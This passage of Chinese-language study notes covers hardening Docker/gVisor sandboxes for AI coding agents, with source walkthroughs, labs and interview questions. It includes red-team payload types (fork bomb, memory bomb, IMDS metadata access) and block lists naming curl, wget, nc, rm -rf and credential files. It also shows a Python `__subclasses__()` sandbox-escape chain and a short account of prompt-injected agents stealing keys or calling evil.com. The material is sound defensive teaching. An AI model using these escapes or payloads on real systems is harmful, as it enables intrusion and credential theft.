| `3_fork_bomb` | `2` / `137` | `True`/`False` | `False` | `40 ~ 3,050 ms` | `< 0.2 MB` | **BLOCKED**：PID 32 触发 `EAGAIN`，进程组超时清空无僵尸 |
| `4_oom_bomb` | **`137`** | `False` | `False` | `60 ~ 180 ms` | `< 0.1 MB` | **BLOCKED**：cgroups v2 立即 `SIGKILL` (`OOMKilled`)，零 Swap 抖动 |
| `5_cpu_loop` | `137` / `-9` | **`True`** | `False` | `~2,030 ms` | `< 0.1 MB` | **BLOCKED**：2 秒硬超时由容器内 `timeout -s KILL` 精准斩杀 |
| `6_stdout_flood` | `-9` / `137` | `False` | **`True`** | **`25 ~ 70 ms`** | **`< 0.5 MB`** | **BLOCKED**：流式读满 `16 KiB` 毫秒级熔断，彻底杜绝控制面 OOM |
| `7_imds_escape` | `1` | `False` | `False` | `35 ~ 75 ms` | `< 0.1 MB` | **BLOCKED**：无外网网卡，内核直接返回 `ENETUNREACH` |

### 3.3 生产级容器沙箱上线检查清单（Engineering Checklist）

- **内核与权限层**：非 root UID（`65534:65534`）；`--cap-drop=ALL`；`no-new-privileges:true`；定制 Seccomp-BPF 显式禁用 `io_uring_*`/`bpf`/`ptrace`/`unshare`；绝不挂载 `docker.sock` 与宿主机敏感目录。
- **文件系统与资源层**：`--read-only`；`/tmp` 加 `noexec,nosuid,nodev,size=64m`；`--memory == --memory-swap`（宿主机关闭 Swap）；`--pids-limit` 与 `OPENBLAS_NUM_THREADS` 匹配；`--ulimit nofile` 与 `--log-driver=none` 防磁盘/FD 耗尽。
- **网络与凭据层**：默认 `--network=none`；联网模式走 `--internal` 网络 + 解析后 IP 钉扎防 DNS Rebinding 的 Egress Proxy（封禁 RFC1918 + `169.254.0.0/16` + IPv4-mapped IPv6）；密钥仅由控制面 Credential Vault 边界注入。
- **编排与生命周期层**：严禁 `proc.communicate()` 承接不可信输出（必须流式限长）；容器内 `timeout -k 1 -s KILL` 双保险进程组强杀；超时/截断会话标脏重建；双 TTL（Idle + Max Lifetime）后台 Reaper + 启动期孤儿容器全清扫。

---

## 4. 融通精讲：开源书 × 公开课 × 标杆源码 × 论文合流

### 4.1 多源知识融通（统一视角与关键洞察）

将 **OWASP 容器安全验证标准（CSVS）**、**`opencontainers/runc`**、**`OpenHands/OpenHands`**、**`google/gvisor`** 与 **`opensandbox-group/OpenSandbox`** 融通到一个统一的威胁模型里，就会发现生产级代码沙箱并不是“往 `docker run` 里死记硬背十几个命令行参数”，而是围绕**四道正交安全边界**做纵深防御（Defense in Depth）：

1. **控制面 / 执行面物理切分（Reasoning vs Execution Plane）**：Agent 推理循环、API 密钥与业务数据库凭据只留在宿主机控制面；容器内部只运行无特权、零密钥的执行守护进程（OpenHands 的 `ActionExecutionServer` 或 OpenSandbox 的 `execd`），两者仅通过受限的 RPC/HTTP 协议交换指令与截断后的 Observation。
2. **宿主机内核攻击面收缩（Syscall Interception）**：标准 `runc` 容器靠 Linux Namespaces + cgroups v2 + Seccomp 限制资源与权限，但仍把宿主机 Linux 内核的 300+ 系统调用直接暴露给恶意代码；**`google/gvisor`（`runsc`）** 在不依赖 KVM 硬件虚拟化的前提下，通过用户态内核 **Sentry** 截获并重实现系统调用、独立进程 **Gofer** 代理文件系统访问，将落到宿主机内核的系统调用压缩至极小集合（约 50~70 个受严密过滤的基础 Syscall）。
3. **进程树与资源确定性回收（No Orphan Processes）**：模型生成的脚本经常 `fork()` 后台守护进程或触发死锁；仅杀死宿主机侧的 `docker exec` 客户端绝不会杀死容器内的孙子进程。必须依赖 **PID Namespace + 进程组 `killpg(-pgid, SIGKILL)` + cgroups `pids.max` / `memory.swap.max=0` / `cgroup.kill`** 实现容器内进程树的一网打尽。
4. **出网治理与无密钥注入（Egress Policy + Credential Brokering）**：高安全沙箱绝不把 `GITHUB_TOKEN` 或 `OPENAI_API_KEY` 塞进容器 `env`；而是由类似 OpenSandbox **Credential Vault / Outbound Proxy** 在控制面边界拦截出向 HTTP 请求，校验域名白名单与 DNS 解析后的目标 IP（封死 RFC1918 与 `169.254.169.254` IMDS 并防 DNS Rebinding），仅在发往受信任端点时由边界代理动态注入鉴权头，做到**沙箱内代码永远看不见原始明文密钥**。

| 维度 | `opencontainers/runc` | `OpenHands/OpenHands` | `google/gvisor` (`runsc`) | `opensandbox-group/OpenSandbox` |
| :--- | :--- | :--- | :--- | :--- |
| **定位层级** | OCI 底层标准容器运行时 | 面向 SWE Agent 的有状态容器运行时与并发编排 | OCI 兼容用户态内核安全沙箱运行时 | 面向通用 AI Agent 的多后端沙箱平台与出网治理层 |
| **执行通信方式** | 直接 `clone/execve` 容器进程（Docker/containerd 底层驱动） | 宿主机 `ActionExecutionClient` ↔ 容器内 FastAPI `ActionExecutionServer` | 透明替换 Docker/containerd 的 `runc`（`--runtime=runsc`） | Control Plane 管生命周期 + 容器内 `execd` 数据面直连执行 |
| **核心安全边界** | Namespaces + cgroups v2 + Capabilities + Seccomp-BPF | 非特权容器 + 隔离工作区卷 + PS1/进程组超时回收 | **Sentry** 用户态拦截 Syscall + **Gofer** 隔离文件访问 | 支持 `runc` / `gVisor` / Kata-Firecracker + **Egress 策略 + Credential Vault** |
| **典型瓶颈与取舍** | 原生 IO/CPU 性能极高，但共享宿主机 Linux 内核 | 仍依赖底层容器运行时隔离；高并发评测需内容哈希分层镜像缓存 | 高频小文件读写与编译（如 `git`、`pytest`、Rust 编译）存在 2~5× Syscall 转发开销 | 平台层编排组件比裸 `docker` 重，但把密钥代理与网络策略从业务代码彻底解耦 |

### 4.2 标杆源码行级深度拆解（模块路径、核心机制与工程取舍）

#### 1) `opencontainers/runc`：C 预启动 `nsexec`、Capabilities 清零、cgroups v2 与 Seccomp-BPF 注入
- **核心模块路径**：
  - `libcontainer/nsenter/nsexec.c`（CGO `__attribute__((constructor))` 预启动器）：**一个极其精彩的 Linux 系统编程细节**——`runc` 主体用 Go 编写，但 Go 运行时一启动就会自动拉起多个操作系统线程（M），而 Linux 内核明确规定**多线程进程禁止调用 `setns(CLONE_NEWUSER)` 或安全切换某些 Namespace**！因此 `runc` 巧妙利用 CGO 构造函数在 Go 运行时初始化之前、进程仍是单线程 C 态时，通过三次 `clone()`（Stage 0 → Parent → Stage 1/2）进入目标 User/Mount/PID/Net Namespaces，再交还控制权给 Go 的 `init` 进程！
  - `libcontainer/standard_init_linux.go`（`linuxStandardInit.Init()`）：容器启动前最后一道安全锁装配流水线——严格按顺序执行 `setupNetwork()` → `prepareRootfs()`（`pivot_root` 切换根文件系统并应用只读 `MS_RDONLY` 标志，**严防 `chroot` 逃逸**）→ `unix.Prctl(unix.PR_SET_NO_NEW_PRIVS, 1, ...)` → `capabilities.ApplyCaps()`（清零 Bounding/Effective/Permitted/Inheritable/Ambient 五组权限位）→ `seccomp.InitSeccomp()`（通过 `prctl(PR_SET_SECCOMP, SECCOMP_MODE_FILTER, ...)` 将编译好的 BPF 字节码装入内核）→ 最后一刻调用 `unix.Exec()` 替换为容器目标进程（注意：Seccomp 必须在 `Exec` 前的最后一刻加载，否则 `runc init` 自己都无法调用 `mount` 与 `pivot_root`！）。
  - `libcontainer/cgroups/fs2/memory.go` & `pids.go`：将 OCI Spec 中的 `Memory`、`MemorySwap`、`Pids.Limit` 精准映射为向 `/sys/fs/cgroup/<slice>/memory.max`、`memory.swap.max`（注意 v2 中 `swap = MemorySwap - Memory`，二者相等才写入 `0`！）与 `pids.max` 的文件写入操作。

#### 2) `google/gvisor`：`runsc`、Sentry 用户态内核、Systrap 快速拦截与 Gofer LISAFS 代理
- **核心模块路径**：
  - `runsc/cmd/run.go` & `runsc/boot/loader.go`：实现完整 OCI Runtime Spec，配置进 Docker `/etc/docker/daemon.json` 后一行 `--runtime=runsc` 无缝替代 `runc`。
  - `pkg/sentry/kernel/task_syscall.go` & `pkg/sentry/syscalls/linux/linux64.go`：Go 语言编写的完整用户态 Linux 内核 **Sentry**，其 `doSyscallInvoke()` 查表分发实现 200+ 常用 Linux 系统调用语义，并内置完整用户态虚拟内存管理（`pkg/sentry/mm/`）、调度器与纯 Go TCP/IP 协议栈 **`netstack`（`pkg/tcpip/`）**。
  - `pkg/sentry/platform/systrap/`：现代 gVisor 的默认高性能拦截平台（替代了早期慢速的 `ptrace` 平台）。`ptrace` 每次拦截系统调用需要触发两次昂贵的内核上下文切换；**Systrap** 利用 `SECCOMP_RET_TRAP` / `SIGSYS` 与用户态共享内存环（Stub Threads），把沙箱进程的系统调用直接在用户态快速交接给 Sentry 处理，将纯 Syscall 拦截延迟大幅砍半！
  - `pkg/sentry/fsimpl/gofer/` 与 `runsc/fsgofer/`：独立隔离的文件系统代理进程 **Gofer**。Sentry 自身被极严苛的 Seccomp-BPF 过滤器（`runsc/boot/filter/`）锁死，**根本没有打开任意宿主机路径的权限**；所有持久化磁盘读写都必须通过 Unix Domain Socket 上的 **LISAFS 协议**（gVisor 专为低延迟设计的现代文件协议，替代早期多跳 9P2000.L）发给 Gofer 校验路径白名单后代理执行。
- **工程权衡**：CPU 密集型计算（如纯 Python 算法、加密计算）由于指令直接在物理 CPU 执行，性能接近原生（~1.05×）；但在高频小文件元数据密集型负载（如 `pip install` 解压数千文件、`git status`、`cargo build`）下，每次 `stat`/`open`/`read` 仍需穿越 `App → Sentry → Gofer → Host Kernel` 四跳边界，整体耗时常比 `runc` 或 Firecracker 慢 **2~5×**。

#### 3) `OpenHands/OpenHands`：`ActionExecutionServer`、进程组超时清理与 32+ 并发 SWE-bench 容器编排
- **核心模块路径**：
  - `openhands/runtime/action_execution_server.py`：常驻沙箱容器内部的 FastAPI 服务端（`ActionExecutionServer`），统一暴露 `/execute_action`、`/alive`、`/upload_file` 端点。
  - `openhands/runtime/impl/action_execution/action_execution_client.py` 与 `openhands/runtime/impl/docker/docker_runtime.py`：宿主机侧客户端与 Docker 生命周期/端口映射管理。
  - `openhands/runtime/utils/bash.py`（基于 `tmux` / `libtmux` 的持久化 Shell 会话状态机）与 `openhands/runtime/builder/docker.py`（两阶段内容哈希镜像缓存）。
- **核心机制与工程取舍**：
  - **为什么不用裸 `docker exec` 而要在容器内常驻 `ActionExecutionServer`？** Coding Agent 往往需要在同一会话内保留 `cd` 工作目录、激活的 conda/venv 环境变量、后台测试 Server 以及 IPython 内核状态。常驻服务端将 Bash、IPython、文件编辑与浏览器动作统一封装为 **Action → Observation** 协议，省去了反复启动 `docker exec` 进程的开销，将单步交互延迟压进毫秒级。
  - **超时与进程树清理**：持久化 Bash 会话通过唯一 PS1 边界标记判断命令是否结束；超时触发时先发 `Ctrl-C (SIGINT)` 尝试保留上下文并抓取已产生的部分 stdout，若命令忽略 `SIGINT` 仍不退出则升级为向整个进程组投递 `SIGKILL` 乃至重建子 Shell，防止僵尸进程占死 `pids.max`。
  - **32+ 并发 SWE-bench 分层镜像缓存**：采用「Base 仓库镜像（固化历史依赖）+ 轻量 OpenHands Runtime 叠加层（仅含执行服务端）」的内容哈希分层策略，将单任务构建拉起从数分钟压缩至秒级，确保 32+ 并发评测无跨任务污染。

#### 4) `opensandbox-group/OpenSandbox`：生命周期控制面、`execd` 数据面与无密钥出网代理
- **核心模块设计**：
  - **Lifecycle Control Plane（`~/.sandbox.toml` 驱动）**：向上提供统一创建/续期/暂停/销毁 API，向下可插拔切换 Docker `runc`、gVisor `runsc` 与 Kubernetes / Kata-Firecracker 后端。
  - **In-Sandbox Data Plane（`execd`）**：静态编译的极简执行守护进程，零外部运行时依赖注入容器，原生支持流式命令执行、文件传输与端口转发。
  - **Outbound Security & Credential Vault**：把出网域名/CIDR 策略与 API 凭据彻底托管到控制面边界代理，容器内仅见占位 Token，从架构层面终结 Prompt Injection 经由 `env` 盗取生产密钥的路径。

### 4.3 经典与前沿论文精要及本地复现桥梁

1. **前沿论文 — OpenHands（Wang et al., ICLR 2025, `arXiv:2407.16741`）**：*OpenHands: An Open Platform for AI Software Developers as Generalist Agents*
   - **解决的核心问题**：早期 Coding Agent 各自手写脆弱的本地子进程或硬编码脚本，既无统一安全隔离执行协议，又难以跨 SWE、Web 与数据分析多领域实现可复现评测。
   - **核心贡献**：提出 **EventStream 事件驱动架构 + Client-Server 沙箱运行时**：Agent 意图统一抽象为类型化不可变 `Action`（`CmdRunAction`、`IPythonRunCellAction`、`FileEditAction`），异步送入隔离容器内的 `ActionExecutionServer` 返回截断后的 `Observation`，依托内容哈希分层容器在 SWE-bench Verified、WebArena、GAIA 等 15 个基准上支撑 32+ 并发无污染评测。
2. **安全架构论文与白皮书 — gVisor Security Architecture & Systrap（Google Cloud / gVisor Engineering）**：
   - **核心洞察**：论证了「Linux 内核共享攻击面（~350 Syscalls） vs 完整硬件虚拟化依赖（`/dev/kvm`）」之间的中间最优解——通过内存安全语言 Go 实现用户态内核 Sentry，将宿主机内核暴露面缩减至 ~50~70 个受严格 Seccomp 过滤的基础系统调用；并通过 **Systrap** 机制在无需 KVM 权限的普通公有云虚机上大幅降低拦截延迟。
3. **经典综述与标准 — Container Security Taxonomy（Sultan et al., IEEE Access 2019, *Container Security: Issues, Challenges, and the Road Ahead*）& OWASP CSVS**：
   - **核心贡献**：系统化归纳了「应用层逃逸 → 容器间横向移动 → 容器到宿主机提权 → 宿主机内核漏洞」四类威胁矩阵，并一一映射到 Namespaces、cgroups v2、Capabilities、Seccomp-BPF、AppArmor/SELinux 与只读根文件系统的纵深控制基线。
- **本地最小复现切入点**：
  1. 先用本节 Kata（`./labs/exercise.py`）跑通跨平台 Tier-0 策略与路径牢笼红队单测；
  2. 再将 §3.1 的 `DockerSandboxManager`（流式截断 + 7 项红队载荷）在本地 Docker 上实测一遍，量化对比「开启 vs 关闭 `--memory-swap == --memory`」的 OOM 响应时间，以及对比「`runc` vs `--runtime=runsc`（若在 Linux）」运行同一份 `pytest` 仓库的耗时倍率。
- **跨阶段衔接**：
  - 底层 Linux 隔离原语（Namespaces / cgroups v2 / Seccomp / OverlayFS）回顾见阶段 0 [container-primitives](/notes/00-foundations/container-primitives/) 与 [linux-process-mem](/notes/00-foundations/linux-process-mem/)；
  - 工具层入参校验、权限审批与出网白名单契约见阶段 1 [tool-gateway](/notes/01-agent-infra-basics/tool-gateway/)，完整提示词注入与能力污点防御见 [agent-security-redteam](/notes/02-agent-infra-advanced/agent-security-redteam/)；
  - 当业务进入公有云多租户场景、无法接受共享宿主机内核风险且必须把重依赖沙箱拉起压进 15~50 ms 时，立即进入下一节 [microvm-warmpool](/notes/02-agent-infra-advanced/microvm-warmpool/)。

### 4.4 融通溯源速查（按需深挖）

| 类型 | 来源 | 已融通的核心要点 | 按需深挖入口 |
| :--- | :--- | :--- | :--- |
| 底层标杆源码 | `opencontainers/runc` | `nsexec.c` CGO 预启动单线程切 Namespace、`pivot_root`、Capabilities 清零、cgroups v2 `swap.max=0` 与 Seccomp 注入时序 | [`opencontainers/runc`](https://github.com/opencontainers/runc) |
| 顶会论文 & 源码 | OpenHands (ICLR 2025, `arXiv:2407.16741`) · `OpenHands/OpenHands` | Client-Server 沙箱架构、`ActionExecutionServer`、进程组超时清理、32+ 并发 SWE-bench 分层镜像编排 | [ICLR '25 Paper](https://arxiv.org/abs/2407.16741) · [`action_execution_server.py`](https://github.com/OpenHands/OpenHands/blob/main/openhands/runtime/action_execution_server.py) |
| 标杆源码 & 白皮书 | `google/gvisor` (`runsc`) | 用户态 Go 内核 Sentry + Gofer LISAFS 代理、Systrap 拦截机制、无 KVM 场景收缩宿主机内核攻击面与 IO 代价 | [`google/gvisor`](https://github.com/google/gvisor) · [gVisor Architecture](https://gvisor.dev/docs/architecture_guide/intro/) |
| 标杆源码 | `opensandbox-group/OpenSandbox` | Control Plane / `execd` Data Plane / Outbound Security 三面分离、Egress 策略与 Credential Vault 无明文密钥代理 | [`opensandbox-group/OpenSandbox`](https://github.com/opensandbox-group/OpenSandbox) |
| 安全标准与综述 | OWASP CSVS · Sultan et al. (IEEE Access '19) | 非特权 UID、Capabilities 全剥离、`no-new-privileges`、只读根文件系统与容器安全威胁模型基线 | [OWASP CSVS](https://github.com/OWASP/Container-Security-Verification-Standard) |

---

## 5. 知识掌握清单
**L1 · 威胁模型与 Linux 内核隔离原语**
- [ ] 能阐明 Reasoning Plane 与 Execution Plane 物理分离的第一性原理，以及为何间接 Prompt Injection 会直接升级为 RCE
- [ ] 能用具体绕过链（`__subclasses__()` 对象图反射、异常栈帧 `f_globals`、C 扩展与 OOM）彻底反驳「Python 进程内 `exec()` + AST 黑名单」方案
- [ ] 熟背并能从内核层解释全套 Docker 加固参数：`--user 65534:65534`、`--cap-drop=ALL`、`no-new-privileges`、`--read-only`、`--tmpfs`（`noexec,nosuid,nodev`）、`--pids-limit`、`--network=none`
- [ ] 理解 Linux cgroups v2 下 `memory.max` 同时涵盖匿名页、Page Cache 与 `tmpfs`，并讲清为何 `--memory-swap` 必须等于 `--memory`（`memory.swap.max=0`）

**L2 · 受控出网、生命周期治理与红队验证**
- [ ] 能手绘并实现安全联网沙箱架构：容器仅接 `--internal` 隔离网桥，经 Egress Proxy 实施域名白名单 + **解析后 IP 钉扎**（封禁 RFC1918、`169.254.0.0/16` 与 IPv4-mapped IPv6，杜绝 DNS Rebinding）
- [ ] 理解无密钥凭据代理（Credential Vault）如何让沙箱访问私有 API / Git 仓库却永远看不到明文 Token
- [ ] 掌握有状态会话沙箱三大防反杀与防泄漏机制：增量流式限长读取（杜绝 `communicate()` OOM）、容器内进程组双保险强杀 + 超时标脏、双 TTL Reaper 与启动孤儿清扫
- [ ] 完成 `./labs/exercise.py` 全部 Kata 单测并通过 `--mode bugs` 观察路径逃逸与策略绕过故障复现

**L3 · 源码机理、选型决策与生产排障**
- [ ] 能逐帧追踪 5 类红队攻击（Fork Bomb / Memory Bomb / IMDS SSRF / RootFS 写入 / `setuid` 与 `io_uring`）对应的内核入口 Syscall、钩子与精确 `errno`/退出码
- [ ] 理解 `runc` 为何必须用 C `nsexec.c` 在 Go 启动前切 Namespace，以及 gVisor Sentry + Systrap + Gofer 的工作原理与小文件 IO 开销来源
- [ ] 熟练运用 `docker inspect`、`/proc/<pid>/status`、`systemd-cgtop`、`vmstat` 与 `dmesg` 排查 `docker.sock` 逃逸、Swap 雪崩与控制面输出炸弹三类生产事故

---

## 6. 红灯驱动动手 Kata 与进阶挑战
### 6.1 内置 Red→Green Kata 操作与设计契约（Tier 0 纯 Python stdlib）

> **Kata 快速开练（红→绿 TDD）**：打开 `./labs/exercise.py` 补全 `# TODO(Kata)`，运行 `python scripts/run-labs.py --node container-sandbox` 验证（参考实现 `--mode solution --no-record`，故障演练 `--mode bugs`）。

1. **先看红灯**：运行 `python scripts/run-labs.py --node container-sandbox`，确认各项安全断言初始为 `[TODO]` 红灯状态。
2. **逐项实现 `./labs/exercise.py` 中的 3 个核心组件**（严格遵守以下边界契约与异常码）：
   - `validate_jail_path(workspace_root, requested_path, *, realpath_fn=os.path.realpath) -> Path`：
     - 含空字节 `\x00` 直接抛 `SandboxViolationError("PATH_ESCAPE", ...)`；
     - 必须对 `workspace_root` 与拼接后的路径分别调用传入的 `realpath_fn`（**切勿硬编码 `os.path.realpath`**，便于单测注入模拟符号链接！）；
     - 关键区分异常码：先用 `os.path.normpath` 判断词法路径是否在 `root_real` 内（`lexical_inside`）；当 `resolved_real.is_relative_to(root_real)` 为 `False` 时，若 `lexical_inside` 为 `True` 说明是符号链接逃逸，抛 `code="SYMLINK_ESCAPE"`，否则（`..` 穿越、绝对路径逃逸、兄弟目录前缀碰撞如 `/ws_secret`）抛 `code="PATH_ESCAPE"`；
     - 拦截敏感文件名（`.env`、`id_rsa`、`id_ed25519`、`credentials`、`shadow`、`passwd` 以及 `.git/config`）→ 抛 `code="PATH_ESCAPE"`。
   - `inspect_command_policy(command, *, allow_network=False, shell_mode=True) -> None`：
     - 拦截 Fork Bomb（`:(){...}`、递归管道函数、`os.fork(`、`multiprocessing...Process`）→ 抛 `code="FORK_BOMB"`；
     - 当 `allow_network=False` 时，拦截外联与云元数据访问（`curl`/`wget`/`nc`/`169.254.169.254`/`http://`/`https://`/`urllib`/`requests`/`httpx`/`socket.socket`）→ 抛 `code="NETWORK_EXFIL"`；
     - 当 `shell_mode=True` 时，拦截 Shell 元字符（`;`、`&&`、`||`、`` ` ``、`$(`、`<`、`>`）与高危破坏命令（`rm -rf`、`dd if=`、`mkfs`、`chmod 777`）→ 抛 `code="FORBIDDEN_COMMAND"`。
   - `PolicySandbox`（`resolve_path` & `run_python(code, *, timeout_s=None) -> ExecResult`）：
     - 先调用 `inspect_command_policy(code, allow_network=self.allow_network, shell_mode=False)` 拦截恶意代码；
     - 构造白名单清洗后的环境变量（仅保留 `PATH`/`SYSTEMROOT`/`WINDIR`/`TEMP`/`TMP`/`LANG` 等基础系统变量，彻底剥离含 `KEY`/`SECRET`/`TOKEN`/`PASS`/`AUTH`/`CREDENTIAL` 的宿主机密钥！）；
     - 使用 `[sys.executable, "-I", "-c", code]` 在 `cwd=self.workspace_root` 中以隔离模式运行子进程；
     - 强制硬超时：捕获 `subprocess.TimeoutExpired` 后立刻 `proc.kill()` 并回收管道，返回 `timed_out=True, exit_code=-1`；
     - 按 `self.max_output_bytes` 截断 `stdout` 与 `stderr`，任一超长时置 `truncated=True`。
3. **转绿验收与故障注入**：运行 `python scripts/run-labs.py --node container-sandbox` 直到全绿 PASS，再运行 `--mode bugs` 亲眼观察未穿透符号链接、未清洗环境变量与缺失输出截断时红队攻击如何得手。

### 6.2 真实 Docker 容器实战 Lab（进阶环境）

#### Lab 1：实现生产级 `DockerSandboxManager` 与有状态工具封装
1. 在 `./labs/sandbox_manager.py` 中基于 §3.1 落地完整的 `DockerSandboxManager`（含 `_read_stream_capped` 流式截断、`write_file`/`read_file`、`cleanup_orphans` 与双 TTL Reaper）。
2. 为其包一层极简工具接口 `run_python(session_id, code)`，测试 Agent 在同一 `session_id` 下连续执行「写入 `data.csv` → 跑 `pandas` 汇总统计 → `read_file` 读取输出报告」的有状态工作流，确认 `idle_ttl_s` 到期后容器被自动销毁（`docker ps -a` 无残留）。
3. **常见坑点**：Windows/macOS 桌面端跑 Docker Desktop 时务必给 `--tmpfs` 加上 `mode=1777`（或 `uid=65534,gid=65534`），否则 `nobody` 用户在 `/workspace` 下会报 `Permission denied`。

#### Lab 2：红队 7 项攻击载荷验收与受控 Egress 代理验证
1. 编写 `./labs/redteam_sandbox_test.py`，逐项发射 7 类载荷并编写自动化断言：Fork Bomb、OOM 炸弹（断言 `exit_code == 137`）、CPU 死循环（2s 强制返回）、500MB `stdout` 输出炸弹（断言 `truncated=True` 且控制面 RSS 增量 `< 5 MB`）、覆写 `/etc/passwd`、读宿主机 `env`、请求 `http://169.254.169.254`。
2. 进阶验证：创建 `docker network create --internal agent-net` 并挂载一台极简 Egress Proxy 容器，仅放行 `pypi.org` / `files.pythonhosted.org`，验证容器内 `pip install` 成功，而访问 `127.0.0.1`、宿主机局域网 IP、`::ffff:169.254.169.254` 与 `169.254.169.254` 一律返回 `403 Forbidden`。

### 6.3 生产级进阶改造挑战（Stretch Challenges）
1. **挑战 1（定制 Seccomp-BPF + `io_uring` 拦截实测）**：将 §2.2 的严格 Seccomp JSON 写入文件并通过 `--security-opt=seccomp=...` 注入沙箱，编写一段调用 `ctypes` 直接触发 `SYS_io_uring_setup`（x86_64 号 425）与 `SYS_bpf`（321）的 C/Python 探针，实测开启定制 Profile 前后从“系统调用可达”变为精确返回 `EPERM (errno=1)`。
2. **挑战 2（抗 DNS Rebinding 的 IP-Pinning Egress Proxy）**：用 Python `asyncio` 实现一个 ~120 行的 HTTP CONNECT / GET 边界代理，要求仅解析一次 DNS，将 `ipaddress.ip_address` 统一做 `ipv4_mapped` 解包并校验 `is_global`（屏蔽全部私有/环回/链路本地/CGNAT 网段），校验通过后直接连向该精确 IP 并在 TLS 握手时通过 `server_hostname` 保持 SNI 验证。
3. **挑战 3（无明文密钥 Credential Brokering 网关）**：在挑战 2 代理中增加路径级令牌注入规则——沙箱内配置假占位头 `X-Proxy-Auth-Profile: github-readonly`，代理验证请求目标为 `https://api.github.com/repos/org/allowed-repo/*` 且方法为 `GET` 时，动态替换为真实 `Authorization: Bearer ...` 头；若 Agent 被注入改发往 `https://evil.com` 或其他仓库，立即拒绝并触发安全告警！

---

## 7. 大厂面试与系统设计闭卷自检题（含折叠参考要点）

1. **【第一性原理】为什么在 Python 进程内用 `exec()` 配合 AST 禁用 `import os`、`eval`、`open`，永远不能替代 OS/容器级沙箱？**

<details>
<summary>参考思路与关键要点</summary>

- **动态语言对象图与运行时逃逸防不胜防**：Python 一切皆对象，攻击者可经 `().__class__.__mro__[1].__subclasses__()` 遍历内存中数百个类找到挂有 `os` 引用的 `__init__.__globals__`；也能借异常栈帧 `tb_frame.f_globals`、格式化字符串或已导入的 `numpy`/`ctypes` C 扩展直接突破 AST 静态限制。
- **彻底缺失资源与凭据隔离**：进程内无法阻止 `bytearray(10**10)` 打爆宿主机内存触发 OOM 崩溃、无法可靠打断卡死在 C 扩展层（不释放 GIL）的死循环，也无法与 Agent 主进程的环境变量密钥和文件系统视图物理隔离。

</details>

2. **【内核与资源机制】在 `docker run` 中设置了 `--memory=256m` 却没有配合设置 `--memory-swap=256m`，容器遭遇内存炸弹时宿主机实际上会发生什么？**

<details>
<summary>参考思路与关键要点</summary>

- **隐式翻倍 Swap 配额**：Docker CLI 中 `--memory-swap` 代表 `RAM + Swap` 总和；省略时默认设为 `2 × --memory`（即允许容器额外占用 256 MiB 磁盘 Swap，cgroups v2 下 `memory.swap.max != 0`）。
- **磁盘 IO 与 `kswapd` 雪崩波及全机**：失控代码随机访问超限内存页时，内核不断把匿名页在物理 RAM 与磁盘 Swap 间换入换出，打满宿主机磁盘 IOPS 与 `kswapd0` CPU，拖垮同机部署的几十个正常沙箱和控制面服务。只有显式设 `--memory-swap` 等于 `--memory`（并在宿主机 `swapoff -a`），超限时才会立刻由 cgroup OOM Killer 干脆利落地 `SIGKILL` 容器内进程（退出码 `137`）。

</details>

3. **【现场定量速算】一台 32 GiB 内存的 Linux 宿主机（cgroups v2，已关闭 Swap），预留 4 GiB 给操作系统与 Docker Daemon、2 GiB 给 Sandbox Orchestrator，剩余 26 GiB 用于混部加固代码沙箱。每个沙箱配置 `--memory=256m --memory-swap=256m --tmpfs /workspace:size=128m --tmpfs /tmp:size=64m --pids-limit=64`。① 请问单个沙箱的真实最坏物理内存上限是 `256 MiB` 还是 `256 + 128 + 64 = 448 MiB`？为什么？② 若保证零内存超卖（100% 最坏情况不触发宿主机全局 OOM），单机最多可并发部署多少个沙箱？③ 如果 Orchestrator 未做流式截断，同时有 8 个沙箱跑 `while True: print('A'*65536)`（每管道缓冲 200 MB 且 UTF-8 解码放大 2×），Orchestrator 会发生什么？**

<details>
<summary>参考思路与定量推导</summary>

- **① 真实最坏上限是 `256 MiB`，而不是 `448 MiB`！**：这是 Linux **cgroups v2 内存核账**的高频硬核考点——在 Linux 内核中，`tmpfs`（基于 shmem）分配的页面**同样记入该容器的 `memory.current` 并受 `memory.max` 统一封顶**！因此即便 `/workspace` 与 `/tmp` 的 `size=` 加起来有 192 MiB，该容器内「匿名堆内存 + `tmpfs` 文件 + Page Cache」三者之和绝不会超过 `256 MiB`（写满 192 MiB `tmpfs` 后，进程只剩约 64 MiB 堆空间可用，再申请即触发 cgroup OOM）。
- **② 零超卖并发上限**：额外考虑每个 `containerd-shim` + 宿主机侧内核结构（dentry/inode/netns）约占 `~16 MiB` 开销，单沙箱宿主机总足迹 $\approx 256 + 16 = 272\text{ MiB}$。可用内存 $26 \times 1024 = 26,624\text{ MiB}$，故安全并发上限：

  $$
  N_{\max} = \lfloor 26,624 / 272 \rfloor = \mathbf{97\text{ 个沙箱}}
  $$

  （生产上通常按活跃工作集比例与 P99 缓冲，保留 15% 安全水位，上线设软上限 ~80 个）。
- **③ Orchestrator 瞬间 OOM 反杀**：8 个沙箱同时向控制面灌入 $8 \times 200\text{ MB} = 1,600\text{ MB}$ 原始字节，加上 Python 扩容拷贝与字符串解码 2× 峰值放大，瞬时需求飙至 **$\approx 3.2\text{ GB} > 2\text{ GiB}$**，直接把 2 GiB 的控制面进程打成 `OOMKilled (Exit 137)`！必须采用流式限长读取器（例如 64 KiB 上限，8 个并发峰值仅 $8 \times 64\text{ KiB} = 512\text{ KiB}$，降低 **6,000+ 倍**！）。

</details>

4. **【受控出网与 SSRF】如果业务需要 Agent 沙箱能联网执行 `pip install` 或抓取文档，如何防止它通过 SSRF 探测宿主机内网服务、云厂商元数据接口以及利用 DNS Rebinding / IPv6 绕过过滤？**

<details>
<summary>参考思路与关键要点</summary>

- **物理切掉直连路由**：沙箱容器绝不接默认 `bridge` 网络，而是放入 Docker `--internal` 隔离网桥（无公网默认路由），强制流量经由边界 **Egress Proxy** 出网。
- **域名白名单 + 单次解析 IP 钉扎（防 DNS Rebinding）**：代理层仅调用一次 `getaddrinfo()`，将结果统一展开（特别包含 **IPv4-mapped IPv6** 如 `::ffff:169.254.169.254`！），硬拦截 `127.0.0.0/8`、`10.0.0.0/8`、`172.16.0.0/12`、`192.168.0.0/16`、`169.254.0.0/16`、`100.64.0.0/10`、`::1/128`、`fc00::/7`、`fe80::/10`；校验通过后**直接向校验过的精确 IP 发起 TCP 连接**（TLS 仍保留原域名 SNI），彻底根除 TOCTOU DNS Rebinding 绕过。
- **凭据代理与速率限流**：私有仓库鉴权头由代理按精确域名与路径动态注入，沙箱内零明文密钥；并对每会话出网字节量与连接数施加限额防慢速外泄或挖矿。

</details>

5. **【漏洞与源码诊断】某工程师编写了如下两段沙箱防护代码，请指出其中隐藏的两个高危生产漏洞，并给出精确修复方案：**
   - 代码 A（路径牢笼）：`real = os.path.realpath(os.path.join("/workspace", req)); assert real.startswith("/workspace")`
